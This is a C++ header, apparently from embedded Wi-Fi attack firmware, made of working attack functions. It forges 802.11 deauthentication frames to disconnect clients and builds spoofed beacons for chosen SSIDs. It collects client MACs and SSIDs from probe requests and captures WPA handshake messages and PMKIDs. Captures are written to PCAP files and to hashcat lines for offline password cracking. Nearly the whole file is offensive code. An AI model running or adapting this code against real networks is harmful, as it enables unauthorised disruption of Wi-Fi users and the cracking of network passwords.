#pragma once
// Funcoes puras dos ataques Wi-Fi: quadros deauth/beacon, leitura de probe request
// e deteccao de EAPOL-Key (handshake/PMKID). Testadas em test/test_wifi_ataques.
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

namespace wifia {

constexpr uint16_t EAPOL_MAX_DADOS = 1024;
inline bool tamanhoEapolValido(uint32_t n) { return n > 0 && n <= EAPOL_MAX_DADOS; }
struct AcaoCaptura { bool progresso, enfileira; };
inline AcaoCaptura acaoCaptura(bool duplicado, bool dadosValidos, uint8_t pendentes, uint8_t capacidade) {
  bool progresso = !duplicado && dadosValidos;
  return {progresso, progresso && pendentes < capacidade};
}

// Deauth 802.11 (24 bytes + reason code). DA = cliente, SA/BSSID = ponto de acesso.
inline size_t montaDeauth(uint8_t out[26], const uint8_t cli[6], const uint8_t bssid[6]) {
  if (!out || !cli || !bssid) return 0;
  memset(out, 0, 26);
  out[0] = 0xC0; out[1] = 0x00;
  memcpy(out + 4, cli, 6);
  memcpy(out + 10, bssid, 6);
  memcpy(out + 16, bssid, 6);
  out[24] = 7; out[25] = 0;
  return 26;
}

// Beacon aberto com SSID, taxas basicas e canal (canal deve bater com o canal do rádio).
inline size_t montaBeacon(uint8_t *out, size_t cap, const char *ssid, const uint8_t bssid[6], uint8_t canal, uint16_t seq) {
  if (!out || !bssid) return 0;
  size_t sl = ssid ? strlen(ssid) : 0;
  if (sl > 32) sl = 32;
  size_t need = 24 + 12 + 2 + sl + 10 + 3;
  if (cap < need) return 0;
  memset(out, 0, need);
  out[0] = 0x80; out[1] = 0x00;
  memset(out + 4, 0xFF, 6);
  memcpy(out + 10, bssid, 6);
  memcpy(out + 16, bssid, 6);
  uint16_t sc = (uint16_t)((seq & 0x0FFF) << 4);
  out[22] = (uint8_t)(sc & 0xFF); out[23] = (uint8_t)(sc >> 8);
  out[32] = 100; out[33] = 0;                               // beacon interval 100 TU
  out[34] = 0x01; out[35] = 0x00;                           // capability: ESS aberta
  size_t i = 36;
  out[i++] = 0; out[i++] = (uint8_t)sl; if (sl) memcpy(out + i, ssid, sl); i += sl;
  static const uint8_t RATES[] = {0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};
  out[i++] = 1; out[i++] = sizeof RATES; memcpy(out + i, RATES, sizeof RATES); i += sizeof RATES;
  out[i++] = 3; out[i++] = 1; out[i++] = canal;
  return i;
}

// Probe request: devolve o MAC do cliente e o SSID procurado (vazio = qualquer).
inline bool analisaProbe(const uint8_t *p, size_t n, uint8_t mac[6], char *ssid, size_t cap) {
  if (!p || n < 24 || (p[0] & 0xFC) != 0x40) return false;
  if (mac) memcpy(mac, p + 10, 6);
  if (ssid && cap) ssid[0] = 0;
  size_t i = 24;
  while (i + 2 <= n) {
    uint8_t tag = p[i], l = p[i + 1];
    if (i + 2 + l > n) break;
    if (tag == 0) {
      size_t k = l < 32 ? l : 32;
      if (ssid && cap) { if (k >= cap) k = cap - 1; memcpy(ssid, p + i + 2, k); ssid[k] = 0; }
      break;
    }
    i += 2 + l;
  }
  return true;
}

struct Eapol {
  uint8_t msg;                    // 1..4
  bool pmkid;                     // KDE 00:0F:AC:04 presente nos dados da chave
  uint8_t pmkidId[16];            // valor do PMKID (KDE), zero se ausente
  uint8_t sta[6], bssid[6];
  uint16_t keyInfo;
  uint8_t replay[8], nonce[32], mic[16];
  uint8_t hdrLen;                 // 802.11 + LLC/SNAP ate o inicio do EAPOL
  uint16_t eapolLen;              // tamanho do pacote EAPOL (cabecalho incluso)
};

// Detecta EAPOL-Key pairwise (4-way handshake) e classifica a mensagem.
inline bool analisaEapol(const uint8_t *p, size_t n, Eapol &e) {
  if (!p || n < 34) return false;
  if ((p[0] & 0x0C) != 0x08) return false;
  uint8_t sub = (uint8_t)(p[0] >> 4);
  if (sub != 0 && sub != 8) return false;
  size_t h = sub == 8 ? 26 : 24;
  if (n < h + 8 + 4) return false;
  const uint8_t *q = p + h;
  if (!(q[0] == 0xAA && q[1] == 0xAA && q[2] == 0x03 && q[3] == 0x00 &&
        q[4] == 0x00 && q[5] == 0x00 && q[6] == 0x88 && q[7] == 0x8E)) return false;
  const uint8_t *ep = q + 8;
  size_t rem = n - h - 8;
  if (ep[1] != 3) return false;                              // EAPOL-Key
  uint16_t blen = (uint16_t)((uint16_t)ep[2] << 8 | ep[3]);
  if (blen < 95 || (size_t)4 + blen > rem) return false;
  uint16_t ki = (uint16_t)((uint16_t)ep[5] << 8 | ep[6]);
  bool pairwise = ki & 0x0008, install = ki & 0x0040, ack = ki & 0x0080, mic = ki & 0x0100, secure = ki & 0x0200;
  if (!pairwise) return false;
  uint8_t msg = 0;
  if (ack && !mic) msg = 1;
  else if (!ack && mic && !secure) msg = 2;
  else if (ack && mic && install) msg = 3;
  else if (!ack && mic && secure) msg = 4;
  if (!msg) return false;
  uint16_t kdLen = (uint16_t)((uint16_t)ep[97] << 8 | ep[98]);
  if ((size_t)kdLen > (size_t)blen - 95) return false;
  const uint8_t *kd = ep + 99;
  bool pmkid = false;
  uint8_t pmkidId[16] = {};
  for (uint16_t i = 0; i + 5 < kdLen; i++) {
    if (!memcmp(kd + i, "\xDD\x14\x00\x0F\xAC\x04", 6)) {
      if (i + 22 <= kdLen) { pmkid = true; memcpy(pmkidId, kd + i + 6, 16); }
      break;
    }
  }
  Eapol r = {};
  r.msg = msg; r.pmkid = pmkid; memcpy(r.pmkidId, pmkidId, 16); r.keyInfo = ki;
  memcpy(r.replay, ep + 9, 8); memcpy(r.nonce, ep + 17, 32); memcpy(r.mic, ep + 81, 16);
  r.hdrLen = (uint8_t)(h + 8); r.eapolLen = (uint16_t)(4 + blen);
  const uint8_t *a1 = p + 4, *a2 = p + 10, *a3 = p + 16;
  uint8_t ds = p[1] & 3;
  if (ds != 1 && ds != 2) return false;
  if (ds == 1) { memcpy(r.bssid, a1, 6); memcpy(r.sta, a2, 6); }
  else if (ds == 2) { memcpy(r.bssid, a2, 6); memcpy(r.sta, a1, 6); }
  else { memcpy(r.bssid, a3, 6); memcpy(r.sta, memcmp(a2, a3, 6) ? a2 : a1, 6); }
  e = r;
  return true;
}

struct ProgressoHandshake {
  uint8_t sta[6], bssid[6];
  uint8_t mask = 0;
  bool pmkid = false, ativo = false;
  uint8_t replay[8] = {}, anonce[32] = {};
  uint32_t visto = 0;
};
inline bool naoZero(const uint8_t *p, size_t n) {
  uint8_t v = 0; for (size_t i = 0; i < n; i++) v |= p[i]; return v != 0;
}

constexpr uint8_t PROGRESSO_CLIENTES = 4;
template <typename P>
inline P *progressoCliente(P *p, size_t n, const uint8_t sta[6], const uint8_t bssid[6], uint32_t agora) {
  if (!p || !n || !sta || !bssid) return nullptr;
  P *livre = nullptr, *velho = nullptr;
  for (size_t i = 0; i < n; i++) {
    if (p[i].ativo && !memcmp(p[i].sta, sta, 6) && !memcmp(p[i].bssid, bssid, 6)) {
      p[i].visto = agora; return p + i;
    }
    if (p[i].ativo) {
      if (!velho || (uint32_t)(agora - p[i].visto) > (uint32_t)(agora - velho->visto)) velho = p + i;
    } else if (!livre) livre = p + i;
  }
  P *r = livre ? livre : velho; if (r) r->visto = agora; return r;
}

inline void acumulaHandshake(ProgressoHandshake &h, const Eapol &e) {
  if (h.ativo && (memcmp(h.sta, e.sta, 6) || memcmp(h.bssid, e.bssid, 6))) {
    h.mask = 0; h.pmkid = false;
  }
  h.ativo = true; memcpy(h.sta, e.sta, 6); memcpy(h.bssid, e.bssid, 6);
  if (e.msg == 1 && !naoZero(e.nonce, sizeof e.nonce)) { h.mask = 0; h.pmkid = false; return; }
  if (e.msg == 2 && (!(h.mask & 1) || memcmp(h.replay, e.replay, 8) || !naoZero(e.nonce, sizeof e.nonce) || !naoZero(e.mic, sizeof e.mic))) {
    h.mask = 0; h.pmkid = false; return;
  }
  if (e.msg == 1) { memcpy(h.replay, e.replay, 8); memcpy(h.anonce, e.nonce, 32); }
  if (e.msg >= 1 && e.msg <= 4) h.mask |= (uint8_t)(1 << (e.msg - 1));
  h.pmkid = h.pmkid || e.pmkid;
}
inline ProgressoHandshake *acumulaHandshake(ProgressoHandshake *p, size_t n, const Eapol &e, uint32_t agora) {
  ProgressoHandshake *h = progressoCliente(p, n, e.sta, e.bssid, agora);
  if (h) acumulaHandshake(*h, e);
  return h;
}
inline bool prontoHandshake(const ProgressoHandshake &h) { return (h.mask & 0x03) == 0x03; }
inline bool prontoHandshake(const ProgressoHandshake *p, size_t n) {
  for (size_t i = 0; i < n; i++) if (prontoHandshake(p[i])) return true;
  return false;
}
inline uint8_t mascaraHandshake(const ProgressoHandshake *p, size_t n) {
  uint8_t m = 0; for (size_t i = 0; i < n; i++) m |= p[i].mask; return m;
}

// EAP-WSC (WPS) sobre EAPOL: registra o progresso sem assumir dados suficientes para Pixie Dust.
struct Wps {
  uint8_t eap;                    // 1=Request (AP->STA), 2=Response (STA->AP)
  uint8_t msgWsc;                 // atributo 0x1022 (tipo da mensagem WSC), 0 se ausente
  uint8_t sta[6], bssid[6];
  uint8_t hdrLen;                 // 802.11 + LLC/SNAP ate o inicio do EAPOL
  uint16_t eapolLen;              // tamanho do pacote EAPOL (cabecalho incluso)
};
struct ProgressoWps { uint16_t mask = 0; uint8_t ultima = 0; bool ativo = false; uint8_t sta[6] = {}, bssid[6] = {}; uint32_t visto = 0; };
inline void acumulaWps(ProgressoWps &p, uint8_t msg, const uint8_t *sta = nullptr, const uint8_t *bssid = nullptr) {
  if (msg < 0x04 || msg > 0x0B) return;
  if (sta && bssid) {
    if (p.ativo && (memcmp(p.sta, sta, 6) || memcmp(p.bssid, bssid, 6))) { p.mask = 0; p.ultima = 0; }
    p.ativo = true; memcpy(p.sta, sta, 6); memcpy(p.bssid, bssid, 6);
  }
  if (msg == 0x04) { p.mask = 1; p.ultima = msg; return; }
  if (msg == 0x05 && p.ultima != 0x04) p.mask = 0;
  p.mask |= (uint16_t)(1u << (msg - 4)); p.ultima = msg;
}
inline ProgressoWps *acumulaWps(ProgressoWps *p, size_t n, uint8_t msg, const uint8_t *sta, const uint8_t *bssid, uint32_t agora) {
  ProgressoWps *w = progressoCliente(p, n, sta, bssid, agora);
  if (w) acumulaWps(*w, msg, sta, bssid);
  return w;
}
inline uint16_t mascaraWps(const ProgressoWps *p, size_t n) {
  uint16_t m = 0; for (size_t i = 0; i < n; i++) m |= p[i].mask; return m;
}

inline bool analisaWps(const uint8_t *p, size_t n, Wps &w) {
  if (!p || n < 34) return false;
  if ((p[0] & 0x0C) != 0x08) return false;
  uint8_t sub = (uint8_t)(p[0] >> 4);
  if (sub != 0 && sub != 8) return false;
  size_t h = sub == 8 ? 26 : 24;
  if (n < h + 8 + 19) return false;
  const uint8_t *q = p + h;
  if (!(q[0] == 0xAA && q[1] == 0xAA && q[2] == 0x03 && q[3] == 0x00 &&
        q[4] == 0x00 && q[5] == 0x00 && q[6] == 0x88 && q[7] == 0x8E)) return false;
  const uint8_t *ep = q + 8;
  size_t rem = n - h - 8;
  if (ep[1] != 0) return false;                              // EAPOL tipo 0 = EAP
  uint16_t blen = (uint16_t)((uint16_t)ep[2] << 8 | ep[3]);
  if (blen < 19 || (size_t)4 + blen > rem) return false;
  const uint8_t *eap = ep + 4;
  if (eap[0] != 1 && eap[0] != 2) return false;              // Request/Response
  if (eap[4] != 0xFE) return false;                          // Expanded
  if (eap[5] != 0x00 || eap[6] != 0x37 || eap[7] != 0x2A) return false;  // vendor WFA
  if (eap[8] != 0 || eap[9] != 0 || eap[10] != 0 || eap[11] != 1) return false;  // Vendor-Type WSC
  Wps r = {};
  r.eap = eap[0]; r.hdrLen = (uint8_t)(h + 8); r.eapolLen = (uint16_t)(4 + blen);
  size_t total = blen;                                       // EAP tem blen bytes a partir de eap
  size_t i = 14;                                             // opcode(1) + flags(1) antes dos TLVs
  while (i + 4 <= total) {
    uint16_t tipo = (uint16_t)((uint16_t)eap[i] << 8 | eap[i + 1]);
    uint16_t len = (uint16_t)((uint16_t)eap[i + 2] << 8 | eap[i + 3]);
    if (i + 4 + len > total) break;
    if (tipo == 0x1022 && len >= 1) { r.msgWsc = eap[i + 4]; break; }
    i += 4 + len;
  }
  const uint8_t *a1 = p + 4, *a2 = p + 10, *a3 = p + 16;
  uint8_t ds = p[1] & 3;
  if (ds != 1 && ds != 2) return false;
  if (ds == 1) { memcpy(r.bssid, a1, 6); memcpy(r.sta, a2, 6); }
  else if (ds == 2) { memcpy(r.bssid, a2, 6); memcpy(r.sta, a1, 6); }
  else { memcpy(r.bssid, a3, 6); memcpy(r.sta, memcmp(a2, a3, 6) ? a2 : a1, 6); }
  w = r;
  return true;
}

// Metadados de seguranca/WPS extraidos dos IEs de beacon ou probe response.
struct Info {
  bool privada = false, wpa = false, rsn = false, wpa3 = false;
  bool pmfCap = false, pmfReq = false, wps = false, wpsLocked = false;
};

inline bool analisaBeacon(const uint8_t *p, size_t n, Info &out, char *ssid = nullptr, size_t cap = 0) {
  if (!p || n < 36) return false;
  uint8_t ft = p[0] & 0xFC;
  if (ft != 0x80 && ft != 0x50) return false;
  Info r;
  r.privada = (p[34] | p[35] << 8) & 0x0010;
  if (ssid && cap) ssid[0] = 0;
  size_t i = 36;
  while (i + 2 <= n) {
    uint8_t tag = p[i], l = p[i + 1];
    if (i + 2 + l > n) break;
    const uint8_t *v = p + i + 2;
    if (tag == 0) {
      if (ssid && cap) { size_t k = l > 32 ? 32 : l; if (k >= cap) k = cap - 1; memcpy(ssid, v, k); ssid[k] = 0; }
    } else if (tag == 48 && l >= 2) {                       // RSN (WPA2/WPA3)
      r.rsn = true;
      uint16_t ver = (uint16_t)(v[0] | v[1] << 8);
      size_t pos = 2;
      if (ver == 1 && pos + 4 <= l) {
        pos += 4;                                           // group cipher
        if (pos + 2 <= l) { uint16_t pc = (uint16_t)(v[pos] | v[pos + 1] << 8); pos += 2; if (pos + 4 * pc > l) pos = l; else pos += 4 * pc; }
        if (pos + 2 <= l) {
          uint16_t ac = (uint16_t)(v[pos] | v[pos + 1] << 8); pos += 2;
          for (uint16_t k = 0; k < ac && pos + 4 <= l; k++, pos += 4) {
            uint8_t tipo = v[pos + 3];
            if (v[pos] == 0x00 && v[pos + 1] == 0x0F && v[pos + 2] == 0xAC && (tipo == 8 || tipo == 9)) r.wpa3 = true;
          }
        }
        if (pos + 2 <= l) {
          uint16_t caps = (uint16_t)(v[pos] | v[pos + 1] << 8);
          r.pmfReq = caps & 0x0040;
          r.pmfCap = r.pmfReq || (caps & 0x0080);
        }
      }
    } else if (tag == 221 && l >= 4 && v[0] == 0x00 && v[1] == 0x50 && v[2] == 0xF2) {
      if (v[3] == 0x01) r.wpa = true;
      else if (v[3] == 0x04) {
        r.wps = true;
        size_t pos = 4;
        while (pos + 4 <= l) {
          uint16_t t = (uint16_t)(v[pos] << 8 | v[pos + 1]);
          uint16_t ln = (uint16_t)(v[pos + 2] << 8 | v[pos + 3]);
          if (pos + 4 + ln > l) break;
          if (t == 0x1057 && ln >= 1) r.wpsLocked = v[pos + 4] != 0;
          pos += 4 + ln;
        }
      }
    }
    i += 2 + l;
  }
  out = r;
  return true;
}

inline void hexbytes(char *out, const uint8_t *v, size_t n, bool upper = true) {
  const char *h = upper ? "0123456789ABCDEF" : "0123456789abcdef";
  for (size_t i = 0; i < n; i++) { out[i * 2] = h[v[i] >> 4]; out[i * 2 + 1] = h[v[i] & 15]; }
}

// Cabecalho global e registro de PCAP (LinkType 127 = IEEE802.11 + radiotap).
inline size_t pcapGlobal(uint8_t out[24]) {
  if (!out) return 0;
  static const uint8_t G[24] = {0xD4, 0xC3, 0xB2, 0xA1, 2, 0, 4, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xFF, 0, 0, 127, 0, 0, 0};
  memcpy(out, G, 24);
  return 24;
}
inline size_t pcapRegistro(uint8_t out[16], uint32_t seg, uint32_t micro, uint32_t len) {
  if (!out) return 0;
  for (int i = 0; i < 4; i++) { out[i] = (uint8_t)(seg >> (8 * i)); out[4 + i] = (uint8_t)(micro >> (8 * i)); out[8 + i] = (uint8_t)(len >> (8 * i)); out[12 + i] = (uint8_t)(len >> (8 * i)); }
  return 16;
}

// Reconstroi um quadro 802.11 Data + LLC/SNAP + EAPOL a partir do payload salvo.
// O EAPOL capturado comeca depois do LLC/SNAP; o sentido define ToDS/FromDS.
inline size_t montaPcapEapol(uint8_t *out, size_t cap, const uint8_t sta[6], const uint8_t bssid[6], bool toDs, const uint8_t *eapol, size_t len) {
  if (!out || !sta || !bssid || !eapol || len < 4) return 0;
  size_t total = 8 + 24 + 8 + len;
  if (cap < total) return 0;
  memset(out, 0, 8);                                        // radiotap: len 8, present 0
  uint8_t *f = out + 8;
  memset(f, 0, 32);
  f[0] = 0x08; f[1] = (uint8_t)(toDs ? 0x01 : 0x02);        // Data; ToDS (STA->AP) ou FromDS (AP->STA)
  if (toDs) { memcpy(f + 4, bssid, 6); memcpy(f + 10, sta, 6); memcpy(f + 16, bssid, 6); }
  else { memcpy(f + 4, sta, 6); memcpy(f + 10, bssid, 6); memcpy(f + 16, bssid, 6); }
  uint8_t *q = f + 24;
  q[0] = 0xAA; q[1] = 0xAA; q[2] = 0x03; q[6] = 0x88; q[7] = 0x8E;
  memcpy(q + 8, eapol, len);
  return total;
}

// Linha hashcat 22000 modo 01 (PMKID). Retorna o tamanho escrito, ou 0 se nao couber.
inline size_t hashcatPmkid(char *out, size_t cap, const uint8_t pmkid[16], const uint8_t bssid[6], const uint8_t sta[6], const char *ssid) {
  if (!out || !pmkid || !bssid || !sta || !ssid) return 0;
  size_t sn = strlen(ssid); if (!sn || sn > 32) return 0;
  char ssidHex[65]; hexbytes(ssidHex, (const uint8_t *)ssid, sn, true); ssidHex[sn * 2] = 0;
  char pm[33], ap[13], st[13];
  hexbytes(pm, pmkid, 16); pm[32] = 0; hexbytes(ap, bssid, 6); ap[12] = 0; hexbytes(st, sta, 6); st[12] = 0;
  int n = snprintf(out, cap, "WPA*01*%s*%s*%s*%s***\n", pm, ap, st, ssidHex);
  return n > 0 && (size_t)n < cap ? (size_t)n : 0;
}
}

#include "wifi_crypto.h"
#include "wifi_wps.h"
#include "wifi_verif.h"
